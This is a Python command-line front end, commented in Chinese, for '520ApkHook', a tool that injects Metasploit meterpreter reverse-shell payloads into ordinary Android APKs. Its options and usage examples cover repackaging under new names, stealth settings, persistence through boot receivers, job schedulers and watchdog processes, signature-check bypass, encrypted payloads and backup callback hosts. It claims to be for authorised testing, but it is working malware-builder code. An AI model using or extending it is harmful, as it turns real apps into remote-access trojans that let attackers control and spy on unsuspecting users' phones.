#!/usr/bin/python3
# -*- coding: utf-8 -*-
"""命令行入口：解析参数、打印说明、调度 pipeline。"""
import argparse
import sys

from utils import config

from . import Print, VERSION, CODENAME, AUTHOR, MAINTAINER
from .texts import LOGO, MODES, MODE_HELP
from .pipeline import Hooker


def ParseArgs(argv=None):
    parser = argparse.ArgumentParser(
        prog='main.py',
        description=f'520ApkHook {VERSION} —— 支持 Android 5.0~17 的 APK 注入工具'
                    f'（original by {AUTHOR} / maintained by {MAINTAINER}）',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=f'''
作者 / Credits:
  原始作者   {AUTHOR}        2021 年初版 520apkhook  {config.UPSTREAM_URL}
  维护者     {MAINTAINER}      Android 11~16 适配 v3.x  {config.PROJECT_URL}
  许可证     {config.LICENSE_NAME}

示例:
  # 加固 + 注入（v3 起宿主 dex 默认明文，任何版本都加载得进来）
  python main.py -n app.apk --lhost 1.2.3.4 --lport 4444 -m 1
  # 只注入 payload，不动原始 dex
  python main.py -n app.apk --lhost 1.2.3.4 --lport 4444 -m 2
  # 只加固（当脱壳/重签工具用）
  python main.py -n app.apk -m 3
  # 只整备：不注入不换壳，只修新版 Android 兼容性并重签
  python main.py -n app.apk -m 4
  # 零改 dex 注入：不换壳、不加密宿主 dex，最不容易把 App 弄崩
  python main.py -n app.apk -m 5 --lhost 1.2.3.4 --lport 4444
  # 先体检，不改文件
  python main.py -n app.apk --analyze
  # 注入 + 马甲包（换包名/显示名）+ 4 并发
  python main.py -n app.apk -m 1 --lhost 1.2.3.4 --lport 4444 \\
      --rename-package com.example.newpkg --label 新名字 --jobs 4
  # 只看计划，不产生 APK
  python main.py -n app.apk -m 1 --lhost h --lport 1 --dry-run
  # 商店拖下来的 .apks / XAPK：自动合并 base + split_config 再注入
  python main.py -n app.apks -m 6 --lhost 1.2.3.4 --lport 4444
  # 整包宿主按 ABI 出变体（各自的签名包，adb install 单装）
  python main.py -n app.apk -m 6 --lhost 1.2.3.4 --lport 4444 --split abi
  # 全套硬化：隐身 + 全保活 + 随机证书 + 签名绕过
  python main.py -n app.apk -m 6 --lhost 1.2.3.4 --lport 4444 \\
      --stealth --keepalive full --cert-profile random --sig-bypass
''')
    parser.add_argument('-n', '--normal-apk', default=None, help='目标 APK 路径')
    parser.add_argument('-m', '--mode', type=int, default=1, choices=(1, 2, 3, 4, 5, 6),
                        help='1=加固+注入(默认,仅≤Android14) 2=仅注入 3=仅加固(仅≤Android14) '
                             '4=仅整备(不注入,修兼容性) '
                             '5=零改 dex 注入(provider,明文 payload) '
                             '6=零改 dex + 加密 payload(Android 8.0+,★推荐)  详见 --mode-help')
    parser.add_argument('-p', '--payload', default='android/meterpreter/reverse_tcp',
                        help='msf payload，支持 reverse_tcp / reverse_http / reverse_https')
    parser.add_argument('--lhost', default=None, help='反弹 IP')
    parser.add_argument('--lport', type=int, default=None, help='反弹端口')
    parser.add_argument('-o', '--output', default=None, help='输出 APK 路径')
    parser.add_argument('--min-sdk', type=int, default=None, help='强制设置 minSdkVersion')
    parser.add_argument('--target-sdk', type=int, default=None, help='强制设置 targetSdkVersion')

    # ---- 马甲包 / 清单相关 ----
    parser.add_argument('--rename-package', default=None, metavar='PKG',
                        help='改包名（马甲包）；类名会补全成旧包名绝对名，dex 类路径不变')
    parser.add_argument('--label', default=None, metavar='NAME',
                        help='改应用显示名（写成字面量，不再依赖 @string/app_name）')
    parser.add_argument('--debuggable', action='store_true', help='打开 android:debuggable')
    parser.add_argument('--no-debuggable', dest='no_debuggable', action='store_true',
                        help='关闭 android:debuggable')

    # ---- 打包 / 签名 ----
    parser.add_argument('--page-align', default=None,
                        help='so 对齐字节数，默认 0x4000(16KB)')
    parser.add_argument('--no-store-libs', action='store_true',
                        help='不把 .so 以 STORED 写入（不推荐）')
    parser.add_argument('--no-fix-app-libs', dest='fix_app_libs', action='store_false',
                        help='不修补 App 自带 .so 的 16KB 对齐')
    parser.add_argument('--seed', type=int, default=None, help='payload 混淆随机种子')
    parser.add_argument('--java', default=None, help='java 可执行文件路径')
    parser.add_argument('--keystore', default=None, help='签名证书路径')
    parser.add_argument('--ks-pass', default=None, help='证书口令')
    parser.add_argument('--key-pass', default=None, help='key 口令（默认同 --ks-pass）')
    parser.add_argument('--no-sign', action='store_true', help='跳过签名')
    parser.add_argument('--no-v1', dest='v1', action='store_false', help='关闭 v1 签名')
    parser.add_argument('--no-v2', dest='v2', action='store_false', help='关闭 v2 签名')
    parser.add_argument('--no-v3', dest='v3', action='store_false', help='关闭 v3 签名')

    # ---- 3.0 新增：加固强度 / 隐蔽 / 拆分包 / 诊断 ----
    parser.add_argument('--hiddenapi', default='auto',
                        choices=('auto', 'direct', 'unsafe', 'inmemory', 'off'),
                        metavar='MODE',
                        help='模式 1/3 壳的隐藏 API 绕过策略：auto(默认，按系统版本挑) / '
                             'direct(仅 Android≤9) / unsafe(Android 10~14) / '
                             'inmemory(Android 8+，落地 dex + DexClassLoader) / off(不绕过)')
    parser.add_argument('--encrypt-dex', dest='encrypt_dex', action='store_true',
                        help='把宿主 dex AES 加密进 assets，由壳在运行时解密注入（模式 1/3）。'
                             '默认关闭：明文 classesN.dex 交给 ART 自己加载，Android 10~15 全版本可用；'
                             '开启后依赖隐藏 API 豁免，仅 Android 9 及以下可靠')
    parser.add_argument('--keepalive', default='service',
                        choices=('service', 'full', 'none'), metavar='LEVEL',
                        help='保活强度：service(默认，只加前台服务) / '
                             'full(前台服务 + BOOT 广播 + JobScheduler + Alarm 自唤醒 + 双进程看门狗) / '
                             'none(不生成任何保活组件)')
    parser.add_argument('--stealth', action='store_true',
                        help='隐蔽优先：随机化资产目录/日志名/壳入口类，关掉 debuggable 与 allowBackup，'
                             '通知文案取原 App 显示名')
    parser.add_argument('--sig-bypass', dest='sig_bypass', action='store_true',
                        help='注入运行时签名改写（先用 --sig-scan 看宿主有没有校验点；'
                             '候选期望值来自静态扫描）')
    parser.add_argument('--no-scan', dest='no_scan', action='store_true',
                        help='跳过签名校验点静态扫描（默认会扫，结果写进 report.json）')
    parser.add_argument('--cert-profile', default=None,
                        choices=('legacy', 'random', 'play', 'self'), metavar='PROFILE',
                        help='签名证书策略：legacy(默认，libs/520.keystore) / '
                             'random(每次构建随机 DN+口令) / play(RSA4096+25年有效期) / '
                             'self(配合 --keystore 用既有证书)')
    parser.add_argument('--legacy-keystore', dest='cert_profile', action='store_const',
                        const='legacy', help='等同 --cert-profile legacy（v2 行为）')
    parser.add_argument('--split', default=None, choices=('abi', 'density'), metavar='KIND',
                        help='额外输出拆分包（abi/density），并生成 install-multiple 脚本')
    parser.add_argument('--abi', default=None, help='拆分包输入选择：目标 ABI（如 arm64-v8a）')
    parser.add_argument('--density', default=None, help='拆分包输入选择：目标屏幕密度（如 xxhdpi/480）')

    # ---- 3.0 新增：payload / handler 扩展 ----
    parser.add_argument('--lhost2', default=None, help='第二反弹地址（负载均衡/备用 handler）')
    parser.add_argument('--lport2', type=int, default=None, help='第二反弹端口')
    parser.add_argument('--payload-file', default=None, metavar='DEX',
                        help='用自定义 payload dex 代替 msf 生成（模块化 payload）')

    # ---- 3.0 新增：诊断 / 输出 / 批量 ----
    parser.add_argument('--doctor', action='store_true',
                        help='装机诊断：adb install → 启动 → 抓 logcat → 按根因给建议')
    parser.add_argument('--device', default=None, metavar='SERIAL', help='--doctor 指定设备序列号')
    parser.add_argument('--json', action='store_true',
                        help='把 report 摘要以 JSON 打到 stdout（便于接脚本/CI）')
    parser.add_argument('--batch', default=None, metavar='DIR',
                        help='批量处理目录下所有 .apk（每个单独出一份产物与报告）')
    parser.add_argument('--gui', action='store_true',
                        help='（可选）启动图形界面；纯命令行模式不受影响，没装 PySide6 会提示')

    # ---- 运行控制 ----
    parser.add_argument('--analyze', action='store_true',
                        help='只体检输入 APK（对齐/so/dex/签名/兼容矩阵），不改任何文件')
    parser.add_argument('--dry-run', action='store_true',
                        help='只打印执行计划，不生成 APK')
    parser.add_argument('--jobs', type=int, default=0,
                        help='并发反编译/回编译/加密的线程数（默认 min(4, CPU)）')
    parser.add_argument('--log', default=None, metavar='FILE', help='把完整输出同时写入日志文件')
    parser.add_argument('--quiet', action='store_true', help='只输出成功/错误行')
    parser.add_argument('--no-payload-start', action='store_true',
                        help='（排障）模式 5 只装探针 provider、不启动 payload，'
                             '用来判断闪退是否由 payload 引起')
    parser.add_argument('--keep-workdir', action='store_true',
                        help='保留上次的 WorkDir（默认每次重建）')
    parser.add_argument('--mode-help', action='store_true',
                        help='逐个说明六种模式（做什么/适用机型/优缺点/怎么选）')
    parser.add_argument('--strict-compat', dest='strict_compat', action='store_true',
                        help='模式与目标 APK 不兼容时直接报错，而不是自动降级')
    parser.add_argument('--about', action='store_true', help='打印作者、来源与许可证信息')
    parser.add_argument('-v', '--version', action='version',
                        version=f'520ApkHook {VERSION} ({CODENAME}) - original by {AUTHOR}, '
                                f'maintained by {MAINTAINER}')
    return parser.parse_args(argv)


def PrintModeHelp():
    """--mode-help：把六种模式讲清楚，顺带给出选择建议。"""
    def pad(text, width):
        """按终端显示宽度补空格（中文算 2 列）。"""
        used = sum(2 if ord(ch) > 0x2E80 else 1 for ch in text)
        return text + ' ' * max(0, width - used)

    lines = []
    lines.append('六种模式说明（选不准时按文末「怎么选」走）')
    lines.append('')
    lines.append('  ' + pad('-m', 4) + pad('模式', 44) + pad('换壳', 6)
                 + pad('加密dex', 9) + pad('加密payload', 13) + '适用机型')
    lines.append('  ' + '-' * 90)
    for m in sorted(MODE_HELP):
        h = MODE_HELP[m]
        lines.append('  ' + pad(str(m), 4) + pad(h['title'], 44)
                     + pad('是' if h['shell'] else '否', 6)
                     + pad('是' if h['encrypt_dex'] else '否', 9)
                     + pad('是' if h['encrypt_payload'] else '否', 13)
                     + h['works_on'])
    lines.append('')

    for m in sorted(MODE_HELP):
        h = MODE_HELP[m]
        lines.append('  ── 模式 %d：%s ──' % (m, h['title']))
        lines.append('     做什么    : %s' % h['do'])
        lines.append('     适用机型  : %s（最低 %s）' % (h['works_on'], h['min_android']))
        lines.append('     需要参数  : %s' % ('--lhost 和 --lport' if h['needs_lport']
                                            else '只要 -n 目标.apk'))
        lines.append('     优点      : %s' % h['pro'])
        lines.append('     缺点/限制 : %s' % h['con'])
        lines.append('     什么时候用: %s' % h['use'])
        lines.append('')

    lines.append('  怎么选：')
    lines.append('    新机型（Android 15/16/17）要加密        ->  -m 6   ★推荐')
    lines.append('    老机型（≤ Android 14）要最高强度加固     ->  -m 1')
    lines.append('    只修兼容性、一个字节都不想动业务代码     ->  -m 4')
    lines.append('    要注入但不要求加密                      ->  -m 5')
    lines.append('    只想给 App 加壳 / 只想验证壳链路         ->  -m 3')
    lines.append('    旧系统上做最小改动的注入                 ->  -m 2')
    lines.append('')
    lines.append('  推荐流程：--analyze 体检 -> -m 4 确认重打包没问题 -> -m 6（或 -m 5）注入')
    lines.append('  详情文档：Readme.md 第 1 章')
    Print.PrintInfo('\n'.join(lines))


def PrintAbout():
    """--about：归属信息。"""
    Print.PrintLogo(LOGO)
    Print.PrintRule(f'520ApkHook {VERSION} ({CODENAME})')
    Print.PrintInfo('\n'.join([
        f'原始作者    : {AUTHOR} <{config.AUTHOR_EMAIL}>',
        '              2021 年初版 520apkhook（注入思路 / 壳 dex / jni 库）',
        f'              原项目: {config.UPSTREAM_URL}',
        f'v2.x 维护   : {MAINTAINER} <{config.MAINTAINER_EMAIL}>',
        '              Android 11~17 适配、AxmlEdit/ApkZipper/ElfAlign 重构',
        f'              本项目: {config.PROJECT_URL}',
        f'许可证      : {config.LICENSE_NAME}（沿用原作者许可证）',
        f'版权        : {config.COPYRIGHT}',
        '适用场景    : 已授权的安全测试、渗透演练与教学研究',
    ]))


def _JsonSummary(report_path, code):
    """--json：把 report.json 的关键字段压成一行 JSON 打到 stdout。"""
    import json
    import os
    data = {}
    if os.path.isfile(report_path):
        try:
            with open(report_path, encoding='utf-8') as fp:
                data = json.load(fp)
        except (OSError, ValueError):
            data = {}
    keys = ('tool', 'mode', 'input', 'output', 'features', 'payload',
            'inject', 'keepalive', 'hiddenapi', 'sigscan', 'sigbypass',
            'entry', 'stealth', 'splits', 'sign', 'verify', 'warnings',
            'errors', 'total_seconds')
    summary = {k: data.get(k) for k in keys if k in data}
    summary['exit_code'] = code
    print(json.dumps(summary, ensure_ascii=False, default=str))
    return code


def _RunDoctor(args):
    """--doctor：装包 → 启动 → 抓 logcat → 按根因给建议。"""
    from . import features
    if not args.normal_apk:
        sys.stderr.write('--doctor 需要 -n/--normal-apk 指定要体检的 APK\n')
        return 1
    result = features.doctor_run(args.normal_apk, device=args.device,
                                 java=getattr(args, 'java', None))
    packages = result.get('package') or '-'
    device = result.get('device') or result.get('reason') or '-'
    if not result.get('ok'):
        # 装不上/起不来也要给结论，不能只丢一句 reason
        Print.PrintRule('装机诊断')
        Print.PrintInfo(f'    device: {device}')
        Print.PrintInfo(f'    package: {packages}')
        Print.PrintInfo(f"    reason: {result.get('reason')}")
        for line in result.get('lines') or []:
            Print.PrintInfo(f'    {line}')
        for adv in result.get('advice') or []:
            Print.PrintInfo(f'    建议: {adv}')
        if result.get('install_out'):
            Print.PrintInfo(f"    安装输出: {result['install_out']}")
        return 2
    Print.PrintRule('装机诊断')
    Print.PrintInfo(f'    device: {device}')
    Print.PrintInfo(f'    package: {packages}')
    for line in result.get('lines') or []:
        Print.PrintInfo(f'    {line}')
    for adv in result.get('advice') or []:
        Print.PrintInfo(f'    建议: {adv}')
    if result.get('report'):
        Print.PrintInfo(f"    report: {result['report']}")
    return 0 if result.get('healthy', True) else 2


def _RunBatch(args):
    """--batch DIR：目录下每个 .apk 单独跑一遍，产物与报告都分开写。"""
    import glob
    import json
    import os
    from .pipeline import Hooker
    folder = args.batch
    if not os.path.isdir(folder):
        sys.stderr.write(f'--batch 不是目录: {folder}\n')
        return 1
    apks = sorted(glob.glob(os.path.join(folder, '*.apk')))
    if not apks:
        sys.stderr.write(f'{folder} 下没有 .apk\n')
        return 1
    outdir = args.output or os.path.join(folder, 'out')
    os.makedirs(outdir, exist_ok=True)
    results = []
    for index, apk in enumerate(apks, 1):
        stem = os.path.splitext(os.path.basename(apk))[0]
        child = argparse.Namespace(**vars(args))
        child.normal_apk = apk
        child.output = os.path.join(outdir, f'{stem}.520.apk')
        child.batch = None
        child.json = False
        child.quiet = True if not getattr(args, 'verbose', False) else args.quiet
        Print.PrintRule(f'[{index}/{len(apks)}] {os.path.basename(apk)}')
        try:
            code = Hooker(child).Run()
        except SystemExit as exc:
            code = int(exc.code or 1)
        results.append({'apk': apk, 'output': child.output, 'exit_code': code})
    path = os.path.join(outdir, 'batch-report.json')
    with open(path, 'w', encoding='utf-8') as fp:
        json.dump(results, fp, ensure_ascii=False, indent=2)
    Print.PrintRule('批量结果')
    for item in results:
        state = 'ok ' if item['exit_code'] == 0 else f"err{item['exit_code']}"
        Print.PrintInfo(f"    [{state}] {os.path.basename(item['apk'])}")
    Print.PrintInfo(f'    汇总: {path}')
    return 0 if all(item['exit_code'] == 0 for item in results) else 2


def _RunGui(args):
    """--gui：可选图形界面；没装 PySide6 就老实说，不影响纯命令行。"""
    hint = ('装图形界面：python -m pip install PySide6\n'
            '纯命令行用法不受影响，例如：\n'
            '  python main.py -n app.apk -m 6 --lhost 1.2.3.4 --lport 4444\n')
    try:
        from .gui import Launch  # noqa: WPS433
        import importlib.util  # noqa: WPS433
        if importlib.util.find_spec('PySide6') is None:
            raise ImportError('未安装 PySide6')
    except Exception as exc:  # noqa: BLE001
        sys.stderr.write(f'图形界面不可用：{exc}\n{hint}')
        return 1
    try:
        return Launch(args)
    except ImportError as exc:
        sys.stderr.write(f'图形界面不可用：{exc}\n{hint}')
        return 1


def main(argv=None):
    args = ParseArgs(argv)
    if args.about:
        PrintAbout()
        return 0
    if getattr(args, 'mode_help', False):
        PrintModeHelp()
        return 0
    if args.page_align:
        try:
            args.page_align = int(str(args.page_align), 0)
        except ValueError:
            sys.stderr.write(f'--page-align 不是合法数字: {args.page_align}\n')
            return 1
    if args.fix_app_libs is False:
        config.OPTIONS['FixAppLibs'] = False

    if getattr(args, 'gui', False):
        return _RunGui(args)
    if getattr(args, 'doctor', False):
        return _RunDoctor(args)
    if getattr(args, 'batch', None):
        return _RunBatch(args)

    if not args.normal_apk:
        sys.stderr.write('缺少 -n/--normal-apk（目标 APK 路径）；'
                         '只想看归属信息可用 --about\n')
        return 1
    hooker = Hooker(args)
    code = hooker.Run()
    if getattr(args, 'json', False):
        return _JsonSummary(hooker.Paths['report'], code)
    return code


if __name__ == '__main__':
    raise SystemExit(main())
